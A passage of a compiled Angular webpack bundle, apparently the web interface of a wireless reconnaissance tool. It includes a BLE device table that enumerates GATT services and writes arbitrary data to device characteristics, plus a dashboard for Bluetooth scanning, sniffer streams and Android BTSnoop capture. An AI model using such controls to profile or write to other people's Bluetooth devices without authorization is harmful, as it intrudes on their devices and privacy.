        tslib__WEBPACK_IMPORTED_MODULE_0__["__metadata"]("design:paramtypes", [_services_api_service__WEBPACK_IMPORTED_MODULE_3__["ApiService"], _services_sort_service__WEBPACK_IMPORTED_MODULE_4__["SortService"], _angular_router__WEBPACK_IMPORTED_MODULE_2__["ActivatedRoute"], _services_omnibar_service__WEBPACK_IMPORTED_MODULE_5__["OmniBarService"]])
    ], AdvancedComponent);
    return AdvancedComponent;
}());



/***/ }),

/***/ "./src/app/components/alive.pipe.ts":
/*!******************************************!*\
  !*** ./src/app/components/alive.pipe.ts ***!
  \******************************************/
/*! exports provided: AlivePipe */
/***/ (function(module, __webpack_exports__, __webpack_require__) {

"use strict";
__webpack_require__.r(__webpack_exports__);
/* harmony export (binding) */ __webpack_require__.d(__webpack_exports__, "AlivePipe", function() { return AlivePipe; });
/* harmony import */ var tslib__WEBPACK_IMPORTED_MODULE_0__ = __webpack_require__(/*! tslib */ "./node_modules/tslib/tslib.es6.js");
/* harmony import */ var _angular_core__WEBPACK_IMPORTED_MODULE_1__ = __webpack_require__(/*! @angular/core */ "./node_modules/@angular/core/fesm5/core.js");


var AlivePipe = /** @class */ (function () {
    function AlivePipe() {
    }
    AlivePipe.prototype.transform = function (item, ms) {
        var now = new Date().getTime(), seen = new Date(item.last_seen).getTime();
        return (now - seen) <= ms;
    };
    AlivePipe = tslib__WEBPACK_IMPORTED_MODULE_0__["__decorate"]([
        Object(_angular_core__WEBPACK_IMPORTED_MODULE_1__["Pipe"])({ name: 'alive' })
    ], AlivePipe);
    return AlivePipe;
}());



/***/ }),

/***/ "./src/app/components/ble-table/ble-table.component.html":
/*!***************************************************************!*\
  !*** ./src/app/components/ble-table/ble-table.component.html ***!
  \***************************************************************/
/*! no static exports found */
/***/ (function(module, exports) {

module.exports = "<div class=\"table-responsive\">\r\n  <table class=\"table table-dark table-sm\">\r\n    <thead>\r\n      <tr>\r\n        <th style=\"width:1%\" sortable-column=\"rssi\" sort-direction=\"asc\">RSSI</th>\r\n        <th style=\"width:1%\" class=\"nowrap\" sortable-column=\"mac\">MAC</th>\r\n        <th sortable-column=\"name\">Name</th>\r\n        <th sortable-column=\"vendor\">Vendor</th>\r\n        <th sortable-column=\"flags\">Flags</th>\r\n        <th style=\"width:1%\" sortable-column=\"connectable\">Connectable</th>\r\n        <th style=\"width:1%\" sortable-column=\"services\">Services</th>\r\n        <th style=\"width:1%\" class=\"nowrap\" sortable-column=\"last_seen\">Seen</th>\r\n      </tr>\r\n    </thead>\r\n    <tbody>\r\n\r\n      <tr *ngIf=\"devices.length == 0\">\r\n        <td colspan=\"7\" align=\"center\">\r\n          <i>empty</i>\r\n        </td>\r\n      </tr>\r\n\r\n      <ng-container *ngFor=\"let device of devices | search: omnibar.query\">\r\n        <tr *ngIf=\"!currDev || currDev.mac == device.mac\" [class.alive]=\"device | alive:100\">\r\n          <td>\r\n            <ui-signal-indicator [signalstrength]=\"device.rssi\"></ui-signal-indicator>\r\n          </td>\r\n          <td>\r\n            <div ngbDropdown [open]=\"visibleMenu == device.mac\">\r\n              <button class=\"btn btn-sm btn-dark btn-action\" ngbDropdownToggle (click)=\"visibleMenu = (visibleMenu == device.mac ? null : device.mac)\">\r\n                {{ device.mac | uppercase }}\r\n              </button>\r\n              <div ngbDropdownMenu class=\"menu-dropdown\">\r\n                <ul>\r\n                  <li>\r\n                    <a (click)=\"visibleMenu = null; clipboard.copy(device.mac.toUpperCase())\">Copy</a>\r\n                  </li>\r\n                  <li>\r\n                    <a (click)=\"visibleMenu = null; setAlias(device)\">Set Alias</a>\r\n                  </li>\r\n                </ul>\r\n              </div>\r\n            </div>\r\n          </td>\r\n          \r\n          <td [class.empty]=\"!device.name && !device.alias\">\r\n            {{ (device.name ? device.name : device.alias ? '' : 'none') | unbash }}\r\n            <span *ngIf=\"device.alias\" (click)=\"setAlias(device)\" class=\"badge badge-pill badge-secondary\" style=\"cursor:pointer;\">\r\n              {{ device.alias }}\r\n            </span>\r\n          </td>\r\n\r\n          <td [class.empty]=\"!device.vendor\">{{ device.vendor ? device.vendor : 'unknown' }}</td>\r\n          <td [class.empty]=\"!device.flags\">{{ device.flags ? device.flags : 'none' }}</td>\r\n          <td align=\"center\">\r\n            <i class=\"fas fa-check\" *ngIf=\"device.connectable\" style=\"color:green\"></i>\r\n            <i class=\"fas fa-times\" *ngIf=\"!device.connectable\" style=\"color:red\"></i>\r\n          </td>\r\n          <td align=\"center\">\r\n            <span *ngIf=\"currScan && device.services.length == 0\" class=\"badge badge-warning\">\r\n              <span *ngIf=\"currScan.mac == device.mac\" ngbTooltip=\"Scanning ...\">\r\n                <span class=\"spinner-border spinner-border-sm\" role=\"status\" aria-hidden=\"true\"></span>\r\n              </span>\r\n              <span *ngIf=\"currScan.mac != device.mac\" ngbTooltip=\"Another device is being scanned ...\">\r\n                <i class=\"fas fa-eye\"></i>\r\n              </span>\r\n            </span>\r\n\r\n            <span *ngIf=\"device.services.length > 0\">\r\n              <span style=\"cursor:pointer;\" class=\"badge badge-danger\" (click)=\"currDev = (currDev ? null : device)\">\r\n                {{ device.services.length }}\r\n                <i *ngIf=\"!currDev\" class=\"fas fa-angle-right\"></i>\r\n                <i *ngIf=\"currDev && currDev.mac == device.mac\" class=\"fas fa-angle-down\"></i>\r\n              </span>\r\n            </span>\r\n\r\n            <span *ngIf=\"!currScan\" style=\"cursor:pointer; margin-left:5px\" class=\"badge badge-warning\" (click)=\"enumServices(device)\">\r\n              <i *ngIf=\"device.services.length == 0\" ngbTooltip=\"Scan\" class=\"fas fa-eye\"></i>\r\n              <i *ngIf=\"device.services.length > 0\" ngbTooltip=\"Refresh\" class=\"fas fa-sync-alt\"></i>\r\n            </span>\r\n          </td>\r\n          <td class=\"time\">{{ device.last_seen | date: 'HH:mm:ss' }}</td>\r\n        </tr>\r\n      </ng-container>\r\n    </tbody>\r\n  </table>\r\n\r\n  <table *ngIf=\"currDev\" class=\"table table-sm table-dark\">\r\n    <thead>\r\n      <tr>\r\n        <th>Handles</th>\r\n        <th>\r\n          <span class=\"badge badge-primary\" style=\"margin-right: 10px\">\r\n          Service\r\n          </span>\r\n          <i class=\"fas fa-chevron-right\"></i>\r\n          <span class=\"badge badge-secondary\" style=\"margin-left: 10px\">\r\n          Characteristics\r\n          </span>\r\n        </th>\r\n        <th>Properties</th>\r\n        <th>Data</th>\r\n        <th width=\"1%\"></th>\r\n      </tr>\r\n    </thead>\r\n    <tbody>\r\n      <ng-container *ngFor=\"let svc of currDev.services\">\r\n      <tr>\r\n        <td>\r\n          {{ svc.handle }}\r\n          <i class=\"fas fa-chevron-right\"></i>\r\n          {{ svc.end_handle }}\r\n        </td>\r\n        <td>\r\n          <span *ngIf=\"svc.name\">\r\n            <span class=\"badge badge-primary\" style=\"margin-right: 10px\">\r\n              {{ svc.name }}\r\n            </span>\r\n            <span class=\"text-muted\">{{ svc.uuid }}</span>\r\n          </span>\r\n          <span *ngIf=\"!svc.name\" class=\"badge badge-primary\">\r\n            {{ svc.uuid }}\r\n          </span>\r\n        </td>\r\n        <td></td>\r\n        <td></td>\r\n      </tr>\r\n      <tr *ngFor=\"let ch of svc.characteristics\">\r\n        <td style=\"padding-left:50px\">\r\n          <span class=\"text-muted\">{{ ch.handle }}</span>\r\n        </td>\r\n        <td style=\"padding-left:50px\"> \r\n          <span *ngIf=\"ch.name\">\r\n            <span class=\"badge badge-secondary\" style=\"margin-right: 10px\">\r\n              {{ ch.name }}\r\n            </span>\r\n            <span class=\"text-muted\">{{ ch.uuid }}</span>\r\n          </span>\r\n          <span *ngIf=\"!ch.name\" class=\"badge badge-secondary\">\r\n            {{ ch.uuid }}\r\n          </span>\r\n        </td>\r\n        <td>\r\n          {{ ch.properties.join(', ') | unbash }}\r\n        </td>\r\n        <td>\r\n          <span class=\"text-muted\">\r\n            {{ ch.data | unbash }}\r\n          </span>\r\n        </td>\r\n        <td>\r\n          <button *ngIf=\"ch.properties.join().indexOf('WRITE') != -1\" class=\"btn btn-sm btn-warning\" ngbTooltip=\"Write\" (click)=\"showWriteModal(currDev, ch)\">\r\n            write\r\n          </button>\r\n        </td>\r\n      </tr>\r\n      </ng-container>\r\n    </tbody>\r\n  </table>\r\n</div>\r\n\r\n<div id=\"writeModal\" class=\"modal fade\" tabindex=\"-1\" role=\"dialog\" aria-labelledby=\"writeModalTitle\">\r\n  <div class=\"modal-dialog\" role=\"document\">\r\n    <div class=\"modal-content\">\r\n      <div class=\"modal-header\">\r\n        <div class=\"modal-title\" id=\"writeModalTitle\">\r\n          <h5>Write Data</h5>\r\n        </div>\r\n        <button type=\"button\" class=\"close\" data-dismiss=\"modal\" aria-label=\"Close\">\r\n          <span aria-hidden=\"true\">&times;</span>\r\n        </button>\r\n      </div>\r\n      <div class=\"modal-body\">\r\n        <form (ngSubmit)=\"doWrite()\">\r\n          <div class=\"form-group row\">\r\n            <label for=\"writeMAC\" class=\"col-sm-1 col-form-label\">MAC</label>\r\n            <div class=\"col-sm\">\r\n              <input type=\"text\" class=\"form-control\" id=\"writeMAC\" value=\"\">\r\n            </div>\r\n          </div>\r\n          <div class=\"form-group row\">\r\n            <label for=\"writeUUID\" class=\"col-sm-1 col-form-label\">UUID</label>\r\n            <div class=\"col-sm\">\r\n              <input type=\"text\" class=\"form-control\" id=\"writeUUID\" value=\"\">\r\n            </div>\r\n          </div>\r\n          <div class=\"form-group row\">\r\n            <label for=\"writeData\" class=\"col-sm-1 col-form-label\">Data</label>\r\n            <div class=\"col-sm\">\r\n              <input type=\"text\" class=\"form-control\" id=\"writeData\" value=\"\">\r\n            </div>\r\n          </div>\r\n          <div class=\"text-right\">\r\n            <button type=\"submit\" class=\"btn btn-dark\">Write</button>\r\n          </div>\r\n        </form>\r\n      </div>\r\n    </div>\r\n  </div>\r\n</div>\r\n\r\n<div id=\"inputModal\" class=\"modal fade\" tabindex=\"-1\" role=\"dialog\" aria-labelledby=\"inputModalTitle\">\r\n  <div class=\"modal-dialog\" role=\"document\">\r\n    <div class=\"modal-content\">\r\n      <div class=\"modal-header\">\r\n        <div class=\"modal-title\">\r\n          <h5 id=\"inputModalTitle\"></h5>\r\n        </div>\r\n        <button type=\"button\" class=\"close\" data-dismiss=\"modal\" aria-label=\"Close\">\r\n          <span aria-hidden=\"true\">&times;</span>\r\n        </button>\r\n      </div>\r\n      <div class=\"modal-body\">\r\n        <form (ngSubmit)=\"doSetAlias()\">\r\n          <div class=\"form-group row\">\r\n            <div class=\"col\">\r\n              <input type=\"text\" class=\"form-control param-input\" id=\"in\" value=\"\">\r\n              <input type=\"hidden\" id=\"inhost\" value=\"\">\r\n            </div>\r\n          </div>\r\n          <div class=\"text-right\">\r\n            <button type=\"submit\" class=\"btn btn-dark\">Ok</button>\r\n          </div>\r\n        </form>\r\n      </div>\r\n    </div>\r\n  </div>\r\n</div>\r\n"

/***/ }),

/***/ "./src/app/components/ble-table/ble-table.component.scss":
/*!***************************************************************!*\
  !*** ./src/app/components/ble-table/ble-table.component.scss ***!
  \***************************************************************/
/*! no static exports found */
/***/ (function(module, exports) {

module.exports = "\n/*# sourceMappingURL=data:application/json;base64,eyJ2ZXJzaW9uIjozLCJzb3VyY2VzIjpbXSwibmFtZXMiOltdLCJtYXBwaW5ncyI6IiIsImZpbGUiOiJzcmMvYXBwL2NvbXBvbmVudHMvYmxlLXRhYmxlL2JsZS10YWJsZS5jb21wb25lbnQuc2NzcyJ9 */"

/***/ }),

/***/ "./src/app/components/ble-table/ble-table.component.ts":
/*!*************************************************************!*\
  !*** ./src/app/components/ble-table/ble-table.component.ts ***!
  \*************************************************************/
/*! exports provided: BleTableComponent */
/***/ (function(module, __webpack_exports__, __webpack_require__) {

"use strict";
__webpack_require__.r(__webpack_exports__);
/* harmony export (binding) */ __webpack_require__.d(__webpack_exports__, "BleTableComponent", function() { return BleTableComponent; });
/* harmony import */ var tslib__WEBPACK_IMPORTED_MODULE_0__ = __webpack_require__(/*! tslib */ "./node_modules/tslib/tslib.es6.js");
/* harmony import */ var _angular_core__WEBPACK_IMPORTED_MODULE_1__ = __webpack_require__(/*! @angular/core */ "./node_modules/@angular/core/fesm5/core.js");
/* harmony import */ var _services_sort_service__WEBPACK_IMPORTED_MODULE_2__ = __webpack_require__(/*! ../../services/sort.service */ "./src/app/services/sort.service.ts");
/* harmony import */ var _services_api_service__WEBPACK_IMPORTED_MODULE_3__ = __webpack_require__(/*! ../../services/api.service */ "./src/app/services/api.service.ts");
/* harmony import */ var _services_omnibar_service__WEBPACK_IMPORTED_MODULE_4__ = __webpack_require__(/*! ../../services/omnibar.service */ "./src/app/services/omnibar.service.ts");
/* harmony import */ var _services_clipboard_service__WEBPACK_IMPORTED_MODULE_5__ = __webpack_require__(/*! ../../services/clipboard.service */ "./src/app/services/clipboard.service.ts");






var BleTableComponent = /** @class */ (function () {
    function BleTableComponent(api, sortService, omnibar, clipboard) {
        this.api = api;
        this.sortService = sortService;
        this.omnibar = omnibar;
        this.clipboard = clipboard;
        this.devices = [];
        this.visibleMenu = "";
        this.currDev = null;
        this.currScan = null;
        this.sort = { field: 'rssi', direction: 'asc', type: '' };
        this.update(this.api.session);
    }
    BleTableComponent.prototype.ngOnInit = function () {
        var _this = this;
        this.api.onNewData.subscribe(function (session) {
            _this.update(session);
        });
        this.sortSub = this.sortService.onSort.subscribe(function (event) {
            _this.sort = event;
            _this.sortService.sort(_this.devices, event);
        });
    };
    BleTableComponent.prototype.ngOnDestroy = function () {
        this.sortSub.unsubscribe();
    };
    BleTableComponent.prototype.setAlias = function (dev) {
        $('#in').val(dev.alias);
        $('#inhost').val(dev.mac);
        $('#inputModalTitle').html('Set alias for ' + dev.mac);
        $('#inputModal').modal('show');
    };
    BleTableComponent.prototype.doSetAlias = function () {
        $('#inputModal').modal('hide');
        var mac = $('#inhost').val();
        var alias = $('#in').val();
        if (alias.trim() == "")
            alias = '""';
        this.api.cmd("alias " + mac + " " + alias);
    };
    BleTableComponent.prototype.enumServices = function (dev) {
        this.currScan = dev;
        this.api.cmd('ble.enum ' + dev.mac);
    };
    BleTableComponent.prototype.showWriteModal = function (dev, ch) {
        $('#writeMAC').val(dev.mac);
        $('#writeUUID').val(ch.uuid);
        $('#writeData').val("FFFFFF");
        $('#writeModal').modal('show');
    };
    BleTableComponent.prototype.doWrite = function () {
        var mac = $('#writeMAC').val();
        var uuid = $('#writeUUID').val();
        var data = $('#writeData').val();
        $('#writeModal').modal('hide');
        this.api.cmd("ble.write " + mac + " " + uuid + " " + data);
    };
    BleTableComponent.prototype.update = function (session) {
        this.currScan = this.api.module('ble.recon').state.scanning;
        // freeze the interface while the user is doing something
        if ($('.menu-dropdown').is(':visible'))
            return;
        var devices = session.ble['devices'];
        if (devices.length == 0)
            this.currDev = null;
        this.sortService.sort(devices, this.sort);
        this.devices = devices;
        if (this.currDev != null) {
            for (var i = 0; i < this.devices.length; i++) {
                var dev = this.devices[i];
                if (dev.mac == this.currDev.mac) {
                    this.currDev = dev;
                    break;
                }
            }
        }
    };
    BleTableComponent = tslib__WEBPACK_IMPORTED_MODULE_0__["__decorate"]([
        Object(_angular_core__WEBPACK_IMPORTED_MODULE_1__["Component"])({
            selector: 'ui-ble-table',
            template: __webpack_require__(/*! ./ble-table.component.html */ "./src/app/components/ble-table/ble-table.component.html"),
            styles: [__webpack_require__(/*! ./ble-table.component.scss */ "./src/app/components/ble-table/ble-table.component.scss")]
        }),
        tslib__WEBPACK_IMPORTED_MODULE_0__["__metadata"]("design:paramtypes", [_services_api_service__WEBPACK_IMPORTED_MODULE_3__["ApiService"], _services_sort_service__WEBPACK_IMPORTED_MODULE_2__["SortService"], _services_omnibar_service__WEBPACK_IMPORTED_MODULE_4__["OmniBarService"], _services_clipboard_service__WEBPACK_IMPORTED_MODULE_5__["ClipboardService"]])
    ], BleTableComponent);
    return BleTableComponent;
}());



/***/ }),

/***/ "./src/app/components/bluetooth-dashboard/bluetooth-dashboard.component.html":
/*!***********************************************************************************!*\
  !*** ./src/app/components/bluetooth-dashboard/bluetooth-dashboard.component.html ***!
  \***********************************************************************************/
/*! no static exports found */
/***/ (function(module, exports) {

module.exports = "<div class=\"container-fluid bluetooth-page\">\n  <div class=\"row\">\n    <div class=\"col-12\">\n      <div class=\"card shadow-sm bg-dark text-light summary-card\">\n        <div class=\"card-body\">\n          <div class=\"btn-toolbar mb-3\">\n            <button class=\"btn btn-sm btn-warning mr-2 mb-2\" (click)=\"run('bt.backend doctor')\">\n              <i class=\"fas fa-stethoscope\"></i> Doctor\n            </button>\n            <button class=\"btn btn-sm btn-secondary mr-2 mb-2\" (click)=\"run('bt.br on')\">\n              <i class=\"fas fa-broadcast-tower\"></i> Scan BR/EDR\n            </button>\n            <button class=\"btn btn-sm btn-secondary mr-2 mb-2\" (click)=\"run('bt.le on')\">\n              <i class=\"fas fa-satellite-dish\"></i> Scan LE\n            </button>\n            <button class=\"btn btn-sm btn-secondary mr-2 mb-2\" (click)=\"run('bt.plugin list')\">\n              <i class=\"fas fa-puzzle-piece\"></i> Refresh Plugins\n            </button>\n            <button class=\"btn btn-sm btn-secondary mb-2\" (click)=\"run('bt.android collect')\">\n              <i class=\"fab fa-android\"></i> Collect BTSnoop\n            </button>\n          </div>\n\n          <div class=\"d-flex justify-content-between align-items-center flex-wrap\">\n            <div>\n              <h4 class=\"mb-1\">Bluetooth Backend</h4>\n              <p class=\"text-muted mb-0\">\n                {{ bluetooth.backend?.name || 'bluing' }}\n                on {{ bluetooth.backend?.platform || 'unknown' }}\n              </p>\n            </div>\n            <span class=\"badge\" [class.badge-success]=\"bluetooth.backend?.available\" [class.badge-danger]=\"!bluetooth.backend?.available\">\n              {{ bluetooth.backend?.available ? 'available' : 'unavailable' }}\n            </span>\n          </div>\n          <div class=\"reason text-warning mt-2\" *ngIf=\"bluetooth.backend?.reason\">\n            {{ bluetooth.backend.reason }}\n          </div>\n          <div class=\"caps mt-3\" *ngIf=\"bluetooth.backend?.capabilities?.length\">\n            <span class=\"badge badge-secondary mr-2 mb-2\" *ngFor=\"let capability of bluetooth.backend.capabilities\">\n              {{ capability.name }}: {{ capability.available ? 'on' : 'off' }}\n            </span>\n          </div>\n        </div>\n      </div>\n    </div>\n  </div>\n\n  <div class=\"row mt-3\">\n    <div class=\"col-12\">\n      <ngb-tabset>\n        <ngb-tab title=\"BR/EDR\">\n          <ng-template ngbTabContent>\n            <table class=\"table table-dark table-sm table-striped mt-3\">\n              <thead>\n                <tr>\n                  <th>MAC</th>\n                  <th>Name</th>\n                  <th>Vendor</th>\n                  <th>Class</th>\n                  <th>RSSI</th>\n                </tr>\n              </thead>\n              <tbody>\n                <tr *ngFor=\"let dev of bluetooth.br_devices\">\n                  <td>{{ dev.mac }}</td>\n                  <td>{{ dev.name || '-' }}</td>\n                  <td>{{ dev.vendor || '-' }}</td>\n                  <td>{{ dev.class || '-' }}</td>\n                  <td>{{ dev.rssi || '-' }}</td>\n                </tr>\n                <tr *ngIf=\"!bluetooth.br_devices || bluetooth.br_devices.length === 0\">\n                  <td colspan=\"5\" class=\"text-muted\">No BR/EDR devices collected.</td>\n                </tr>\n              </tbody>\n            </table>\n          </ng-template>\n        </ngb-tab>\n\n        <ngb-tab title=\"LE\">\n          <ng-template ngbTabContent>\n            <table class=\"table table-dark table-sm table-striped mt-3\">\n              <thead>\n                <tr>\n                  <th>MAC</th>\n                  <th>Name</th>\n                  <th>Vendor</th>\n                  <th>Type</th>\n                  <th>RSSI</th>\n                  <th>Flags</th>\n                </tr>\n              </thead>\n              <tbody>\n                <tr *ngFor=\"let dev of bluetooth.le_devices\">\n                  <td>{{ dev.mac }}</td>\n                  <td>{{ dev.name || '-' }}</td>\n                  <td>{{ dev.vendor || '-' }}</td>\n                  <td>{{ dev.address_type || '-' }}</td>\n                  <td>{{ dev.rssi || '-' }}</td>\n                  <td>{{ dev.flags || '-' }}</td>\n                </tr>\n                <tr *ngIf=\"!bluetooth.le_devices || bluetooth.le_devices.length === 0\">\n                  <td colspan=\"6\" class=\"text-muted\">No LE devices collected.</td>\n                </tr>\n              </tbody>\n            </table>\n          </ng-template>\n        </ngb-tab>\n\n        <ngb-tab title=\"Profiles\">\n          <ng-template ngbTabContent>\n            <div class=\"profile-card card bg-dark text-light mt-3\" *ngFor=\"let profile of bluetooth.gatt_profiles\">\n              <div class=\"card-body\">\n                <div class=\"d-flex justify-content-between\">\n                  <h5 class=\"mb-1\">{{ profile.address }}</h5>\n                  <span class=\"text-muted\">{{ profile.source }}</span>\n                </div>\n                <div *ngFor=\"let service of profile.services\" class=\"service-row\">\n                  <div class=\"font-weight-bold\">{{ service.uuid }} <span class=\"text-muted\">{{ service.name }}</span></div>\n                  <div class=\"char-row text-muted\" *ngFor=\"let ch of service.characteristics\">\n                    {{ ch.uuid }} {{ ch.name }} <span *ngIf=\"ch.properties?.length\">[{{ ch.properties.join(', ') }}]</span>\n                  </div>\n                </div>\n                <div class=\"text-muted\" *ngIf=\"!profile.services || profile.services.length === 0\">No services captured.</div>\n              </div>\n            </div>\n            <div *ngIf=\"!bluetooth.gatt_profiles || bluetooth.gatt_profiles.length === 0\" class=\"text-muted mt-3\">\n              No GATT profiles captured.\n            </div>\n          </ng-template>\n        </ngb-tab>\n\n        <ngb-tab title=\"Controllers\">\n          <ng-template ngbTabContent>\n            <table class=\"table table-dark table-sm table-striped mt-3\">\n              <thead>\n                <tr>\n                  <th>ID</th>\n                  <th>Name</th>\n                  <th>Address</th>\n                  <th>Transport</th>\n                </tr>\n              </thead>\n              <tbody>\n                <tr *ngFor=\"let ctrl of bluetooth.controllers\">\n                  <td>{{ ctrl.id }}</td>\n                  <td>{{ ctrl.name }}</td>\n                  <td>{{ ctrl.address }}</td>\n                  <td>{{ ctrl.transport || '-' }}</td>\n                </tr>\n                <tr *ngIf=\"!bluetooth.controllers || bluetooth.controllers.length === 0\">\n                  <td colspan=\"4\" class=\"text-muted\">No controllers reported.</td>\n                </tr>\n              </tbody>\n            </table>\n          </ng-template>\n        </ngb-tab>\n\n        <ngb-tab title=\"Sniffers\">\n          <ng-template ngbTabContent>\n            <table class=\"table table-dark table-sm table-striped mt-3\">\n              <thead>\n                <tr>\n                  <th>ID</th>\n                  <th>Type</th>\n                  <th>Status</th>\n                  <th>Started</th>\n                </tr>\n              </thead>\n              <tbody>\n                <tr *ngFor=\"let stream of bluetooth.sniffers\">\n                  <td>{{ stream.id }}</td>\n                  <td>{{ stream.type }}</td>\n                  <td>{{ stream.status }}</td>\n                  <td>{{ stream.started_at }}</td>\n                </tr>\n                <tr *ngIf=\"!bluetooth.sniffers || bluetooth.sniffers.length === 0\">\n                  <td colspan=\"4\" class=\"text-muted\">No active stream sessions.</td>\n                </tr>\n              </tbody>\n            </table>\n          </ng-template>\n        </ngb-tab>\n\n        <ngb-tab title=\"Android\">\n          <ng-template ngbTabContent>\n            <table class=\"table table-dark table-sm table-striped mt-3\">\n              <thead>\n                <tr>\n                  <th>ID</th>\n                  <th>Source</th>\n                  <th>File</th>\n                  <th>Collected</th>\n                </tr>\n              </thead>\n              <tbody>\n                <tr *ngFor=\"let capture of bluetooth.android_captures\">\n                  <td>{{ capture.id }}</td>\n                  <td>{{ capture.source || '-' }}</td>\n                  <td>{{ capture.file || '-' }}</td>\n                  <td>{{ capture.collected_at }}</td>\n                </tr>\n                <tr *ngIf=\"!bluetooth.android_captures || bluetooth.android_captures.length === 0\">\n                  <td colspan=\"4\" class=\"text-muted\">No Android captures collected.</td>\n                </tr>\n              </tbody>\n            </table>\n          </ng-template>\n        </ngb-tab>\n\n        <ngb-tab title=\"Plugins\">\n          <ng-template ngbTabContent>\n            <table class=\"table table-dark table-sm table-striped mt-3\">\n              <thead>\n                <tr>\n                  <th>Name</th>\n                  <th>Version</th>\n                  <th>Description</th>\n                </tr>\n              </thead>\n              <tbody>\n                <tr *ngFor=\"let plugin of bluetooth.plugins\">\n                  <td>{{ plugin.name }}</td>\n                  <td>{{ plugin.version || '-' }}</td>\n                  <td>{{ plugin.description || '-' }}</td>\n                </tr>\n                <tr *ngIf=\"!bluetooth.plugins || bluetooth.plugins.length === 0\">\n                  <td colspan=\"3\" class=\"text-muted\">No backend plugins discovered.</td>\n                </tr>\n              </tbody>\n            </table>\n          </ng-template>\n        </ngb-tab>\n      </ngb-tabset>\n    </div>\n  </div>\n</div>\n"

/***/ }),

/***/ "./src/app/components/bluetooth-dashboard/bluetooth-dashboard.component.scss":
/*!***********************************************************************************!*\
  !*** ./src/app/components/bluetooth-dashboard/bluetooth-dashboard.component.scss ***!
  \***********************************************************************************/
/*! no static exports found */
/***/ (function(module, exports) {

module.exports = ".bluetooth-page .summary-card {\n  border: 1px solid rgba(255, 255, 255, 0.08);\n}\n\n.bluetooth-page .reason {\n  font-size: 0.9rem;\n}\n\n.bluetooth-page .service-row {\n  margin-top: 0.8rem;\n  padding-top: 0.8rem;\n  border-top: 1px solid rgba(255, 255, 255, 0.08);\n}\n\n.bluetooth-page .char-row {\n  font-size: 0.9rem;\n  padding-left: 1rem;\n}\n\n.bluetooth-page .profile-card {\n  border: 1px solid rgba(255, 255, 255, 0.08);\n  margin-bottom: 1rem;\n}\n/*# sourceMappingURL=data:application/json;base64,eyJ2ZXJzaW9uIjozLCJzb3VyY2VzIjpbInNyYy9hcHAvY29tcG9uZW50cy9ibHVldG9vdGgtZGFzaGJvYXJkL0Q6XFxiZXR0ZXJjYXBcXG1vZHVsZXNcXHVpXFx3ZWItc3JjL3NyY1xcYXBwXFxjb21wb25lbnRzXFxibHVldG9vdGgtZGFzaGJvYXJkXFxibHVldG9vdGgtZGFzaGJvYXJkLmNvbXBvbmVudC5zY3NzIiwic3JjL2FwcC9jb21wb25lbnRzL2JsdWV0b290aC1kYXNoYm9hcmQvYmx1ZXRvb3RoLWRhc2hib2FyZC5jb21wb25lbnQuc2NzcyJdLCJuYW1lcyI6W10sIm1hcHBpbmdzIjoiQUFBQTtFQUNFLDJDQUFBO0FDQ0Y7O0FERUE7RUFDRSxpQkFBQTtBQ0NGOztBREVBO0VBQ0Usa0JBQUE7RUFDQSxtQkFBQTtFQUNBLCtDQUFBO0FDQ0Y7O0FERUE7RUFDRSxpQkFBQTtFQUNBLGtCQUFBO0FDQ0Y7O0FERUE7RUFDRSwyQ0FBQTtFQUNBLG1CQUFBO0FDQ0YiLCJmaWxlIjoic3JjL2FwcC9jb21wb25lbnRzL2JsdWV0b290aC1kYXNoYm9hcmQvYmx1ZXRvb3RoLWRhc2hib2FyZC5jb21wb25lbnQuc2NzcyIsInNvdXJjZXNDb250ZW50IjpbIi5ibHVldG9vdGgtcGFnZSAuc3VtbWFyeS1jYXJkIHtcbiAgYm9yZGVyOiAxcHggc29saWQgcmdiYSgyNTUsIDI1NSwgMjU1LCAwLjA4KTtcbn1cblxuLmJsdWV0b290aC1wYWdlIC5yZWFzb24ge1xuICBmb250LXNpemU6IDAuOXJlbTtcbn1cblxuLmJsdWV0b290aC1wYWdlIC5zZXJ2aWNlLXJvdyB7XG4gIG1hcmdpbi10b3A6IDAuOHJlbTtcbiAgcGFkZGluZy10b3A6IDAuOHJlbTtcbiAgYm9yZGVyLXRvcDogMXB4IHNvbGlkIHJnYmEoMjU1LCAyNTUsIDI1NSwgMC4wOCk7XG59XG5cbi5ibHVldG9vdGgtcGFnZSAuY2hhci1yb3cge1xuICBmb250LXNpemU6IDAuOXJlbTtcbiAgcGFkZGluZy1sZWZ0OiAxcmVtO1xufVxuXG4uYmx1ZXRvb3RoLXBhZ2UgLnByb2ZpbGUtY2FyZCB7XG4gIGJvcmRlcjogMXB4IHNvbGlkIHJnYmEoMjU1LCAyNTUsIDI1NSwgMC4wOCk7XG4gIG1hcmdpbi1ib3R0b206IDFyZW07XG59XG4iLCIuYmx1ZXRvb3RoLXBhZ2UgLnN1bW1hcnktY2FyZCB7XG4gIGJvcmRlcjogMXB4IHNvbGlkIHJnYmEoMjU1LCAyNTUsIDI1NSwgMC4wOCk7XG59XG5cbi5ibHVldG9vdGgtcGFnZSAucmVhc29uIHtcbiAgZm9udC1zaXplOiAwLjlyZW07XG59XG5cbi5ibHVldG9vdGgtcGFnZSAuc2VydmljZS1yb3cge1xuICBtYXJnaW4tdG9wOiAwLjhyZW07XG4gIHBhZGRpbmctdG9wOiAwLjhyZW07XG4gIGJvcmRlci10b3A6IDFweCBzb2xpZCByZ2JhKDI1NSwgMjU1LCAyNTUsIDAuMDgpO1xufVxuXG4uYmx1ZXRvb3RoLXBhZ2UgLmNoYXItcm93IHtcbiAgZm9udC1zaXplOiAwLjlyZW07XG4gIHBhZGRpbmctbGVmdDogMXJlbTtcbn1cblxuLmJsdWV0b290aC1wYWdlIC5wcm9maWxlLWNhcmQge1xuICBib3JkZXI6IDFweCBzb2xpZCByZ2JhKDI1NSwgMjU1LCAyNTUsIDAuMDgpO1xuICBtYXJnaW4tYm90dG9tOiAxcmVtO1xufSJdfQ== */"

/***/ }),

/***/ "./src/app/components/bluetooth-dashboard/bluetooth-dashboard.component.ts":
/*!*********************************************************************************!*\
  !*** ./src/app/components/bluetooth-dashboard/bluetooth-dashboard.component.ts ***!
  \*********************************************************************************/
/*! exports provided: BluetoothDashboardComponent */
/***/ (function(module, __webpack_exports__, __webpack_require__) {

"use strict";
__webpack_require__.r(__webpack_exports__);
/* harmony export (binding) */ __webpack_require__.d(__webpack_exports__, "BluetoothDashboardComponent", function() { return BluetoothDashboardComponent; });
/* harmony import */ var tslib__WEBPACK_IMPORTED_MODULE_0__ = __webpack_require__(/*! tslib */ "./node_modules/tslib/tslib.es6.js");
/* harmony import */ var _angular_core__WEBPACK_IMPORTED_MODULE_1__ = __webpack_require__(/*! @angular/core */ "./node_modules/@angular/core/fesm5/core.js");
